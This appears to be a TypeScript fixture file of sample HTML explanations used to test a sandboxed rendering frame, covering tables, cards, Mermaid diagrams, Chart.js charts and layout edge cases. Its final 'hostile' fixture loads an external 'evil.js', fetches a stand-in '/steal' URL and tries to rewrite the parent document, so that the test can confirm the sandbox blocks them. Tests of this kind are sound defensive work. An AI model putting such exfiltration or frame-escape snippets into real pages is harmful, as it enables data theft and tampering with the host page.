// Example explanations covering everything the frame styles or loads, plus
// the edge cases. The gallery (/explanations.html) shows them all, and
// `pnpm verify:explanations` checks them in dark and light.
//
// expect:
//   svg      Mermaid rendered a diagram
//   canvas   Chart.js drew something
//   scrolls  taller than the cap, so the frame must scroll
//   blocked  the sandbox must block at least one request or script

export interface ExplanationFixture {
  readonly name: string
  readonly html: string
  readonly expect?: ReadonlyArray<"svg" | "canvas" | "scrolls" | "blocked">
}

export const fixtures: ReadonlyArray<ExplanationFixture> = [
  {
    name: "table",
    html: `<h3>Who sees an edited answer?</h3>
<table>
  <tr><th>Who</th><th>Today</th><th>Option</th></tr>
  <tr><td>Agent</td><td>Original only</td><td><mark>Original + correction</mark></td></tr>
  <tr><td>Ticket</td><td>Last version</td><td>Last version</td></tr>
  <tr><td>Transcript note</td><td>Both</td><td>Both, marked <span class="tag warn">edited</span></td></tr>
</table>`
  },
  {
    name: "cards",
    html: `<h3>Who may edit an old answer?</h3>
<div class="cards">
  <div class="card"><h4>Author only</h4><p>Simple, but leads can't fix mistakes.</p></div>
  <div class="card good"><h4>Author + lead</h4><p>Fits <code>Permissions.canEdit</code> as it is.</p></div>
  <div class="card bad"><h4>Everyone</h4><p>No audit trail in <code>AnswerLog</code>.</p></div>
</div>`
  },
  {
    name: "stats",
    html: `<div class="stats">
  <div class="stat"><b>3</b><span>roles can write</span></div>
  <div class="stat warn"><b>14 days</b><span>retention today</span></div>
  <div class="stat bad"><b>0</b><span>tests on this path</span></div>
</div>`
  },
  {
    name: "flow and steps",
    html: `<h3>Lifecycle of an answer</h3>
<div class="flow"><span>Draft</span><span class="good">Submitted</span><span>Edited</span><span class="warn">Archived</span><span class="bad">Deleted</span></div>
<ol class="steps">
  <li>The team records an answer.</li>
  <li>Hex transcribes it on the laptop.</li>
  <li>Claude reads it in the next round.</li>
</ol>`
  },
  {
    name: "callout, tags and pairs",
    html: `<div class="callout warn"><p>After archiving, editing is <span class="tag bad">not possible</span> today.</p></div>
<div class="callout"><p>Default callout, for the one thing to notice.</p></div>
<dl class="kv">
  <dt>Endpoint</dt><dd><code>PATCH /answers/:id</code></dd>
  <dt>Owner</dt><dd>Team Platform</dd>
  <dt>Status</dt><dd><span class="tag good">live</span> <span class="tag">v2</span></dd>
</dl>
<p class="muted">Muted text for a side remark.</p>`
  },
  {
    name: "code change",
    html: `<h3>The check today</h3>
<pre><code>export const canEdit = (user: User, answer: Answer) =>
<span class="del">  user.id === answer.authorId</span>
<span class="add">  user.id === answer.authorId || user.role === "lead"</span></code></pre>
<p>Only <code>canEdit</code> changes; the API already calls it.</p>`
  },
  {
    name: "mermaid flowchart",
    expect: ["svg"],
    html: `<h3>Where the answer goes</h3>
<pre class="mermaid">
flowchart LR
  Mic --> Hex --> Session
  Session --> Claude
  Session --> GitLab
</pre>`
  },
  {
    name: "mermaid sequence",
    expect: ["svg"],
    html: `<pre class="mermaid">
sequenceDiagram
  participant UI
  participant API
  participant Claude
  UI->>API: grill
  API->>Claude: issue + code
  Claude-->>API: questions
  API-->>UI: session
</pre>`
  },
  {
    name: "mermaid state",
    expect: ["svg"],
    html: `<pre class="mermaid">
stateDiagram-v2
  [*] --> Open
  Open --> Answered
  Open --> Skipped
  Answered --> [*]
</pre>`
  },
  {
    name: "bar chart",
    expect: ["canvas"],
    html: `<h3>Edits per week</h3>
<canvas id="c"></canvas>
<script>new Chart(document.getElementById("c"), { type: "bar", data: { labels: ["w1", "w2", "w3", "w4"], datasets: [
  { label: "Re-recorded", data: [3, 5, 2, 6] }, { label: "Typed", data: [1, 2, 4, 3] }] } })</script>`
  },
  {
    name: "line chart",
    expect: ["canvas"],
    html: `<canvas id="c"></canvas>
<script>new Chart(document.getElementById("c"), { type: "line", data: { labels: ["Jan", "Feb", "Mar", "Apr", "May"], datasets: [
  { label: "p95 ms", data: [420, 380, 510, 300, 280], tension: 0.3 }] } })</script>`
  },
  {
    name: "doughnut chart",
    expect: ["canvas"],
    html: `<canvas id="c"></canvas>
<script>new Chart(document.getElementById("c"), { type: "doughnut", data: { labels: ["Spoken", "Typed", "Skipped", "Open"], datasets: [
  { data: [12, 4, 2, 3] }] }, options: { aspectRatio: 2 } })</script>`
  },
  {
    name: "tiny",
    html: `<p>One line is enough here.</p>`
  },
  {
    name: "dutch",
    html: `<h3>Wie ziet een bewerking van een oud antwoord?</h3>
<p>Nu ziet alleen de <mark>auteur</mark> de correctie; het ticket toont de laatste versie.</p>`
  },
  {
    name: "long",
    expect: ["scrolls"],
    html: `<h3>Every endpoint that touches answers</h3>
<table><tr><th>Endpoint</th><th>Checks</th></tr>
${Array.from({ length: 40 }, (_, i) => `<tr><td><code>/answers/${i}</code></td><td>canEdit</td></tr>`).join("\n")}
</table>`
  },
  {
    name: "wide",
    html: `<pre><code>const aVeryLongLineThatWouldNormallyBreakTheLayout = someFunction(withArguments, andMoreArguments, andEvenMoreArguments, untilItOverflows)</code></pre>
<table><tr><th>A</th><th>B</th></tr><tr><td>averyveryveryveryveryveryveryveryverylongwordwithoutspaces</td><td>x</td></tr></table>`
  },
  {
    name: "hostile",
    expect: ["blocked"],
    html: `<p>This one tries to escape: all of it must be blocked.</p>
<img src="https://example.com/pixel.png" alt="">
<script src="https://example.com/evil.js"></script>
<script>fetch("https://example.com/steal").catch(() => {})</script>
<script>try { parent.document.title = "pwned" } catch {}</script>`
  }
]
